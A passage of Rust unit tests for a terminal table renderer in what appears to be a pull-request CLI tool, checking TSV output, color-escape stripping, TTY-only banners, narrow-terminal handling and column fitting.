        assert_eq!(t.render_to_string(), "a^Ib\n");
        // A cell gea drew is not defanged, and still cannot split the row.
        let mut t = Table::new(&Term::piped());
        t.row([Cell::drawn("a\tb"), Cell::drawn("c\nd")]);
        assert_eq!(t.render_to_string(), "a b\tc d\n");
    }

    /// Bug this prevents: leaking SGR escapes into TSV when `CLICOLOR_FORCE` is set while
    /// piping. The user asked for color on their terminal, not inside a machine-read field.
    #[test]
    fn tsv_strips_escapes() {
        let mut t = Table::new(&Term::piped());
        t.row([Cell::drawn("\x1b[32mopen\x1b[0m")]);
        assert_eq!(t.render_to_string(), "open\n");
    }

    /// Bug this prevents: hardcoding `Showing N of M` in the renderer, or printing it into a
    /// pipe where it becomes a bogus first record.
    #[test]
    fn banner_is_a_tty_only_hook() {
        let mut t = sample(&Term::tty(80));
        t.banner("Showing 2 of 40 pull requests");
        assert!(t.render_to_string().starts_with("Showing 2 of 40 pull requests\n\n"));

        let mut t = sample(&Term::piped());
        t.banner("Showing 2 of 40 pull requests");
        assert!(!t.render_to_string().contains("Showing"));
    }

    /// Bug this prevents: `fit` producing a zero width (division by the number of columns, or
    /// saturating subtraction reaching 0) and then panicking in `truncate_visible`.
    #[test]
    fn absurdly_narrow_terminals_do_not_panic() {
        for width in [1usize, 2, 3, 4, 5] {
            let mut t = Table::new(&Term::tty(width));
            t.headers(["AAAA", "BBBB", "CCCC"]);
            t.name_row(["1111", "2222", "3333"]);
            let out = t.render_to_string();
            assert!(!out.is_empty());
        }
    }

    /// Bug this prevents: reflowing a table that already fits, so adding one short row
    /// visibly rewraps every other row.
    #[test]
    fn widths_that_fit_are_used_verbatim() {
        assert_eq!(fit(&[3, 4, 5], 80), vec![3, 4, 5]);
    }
}
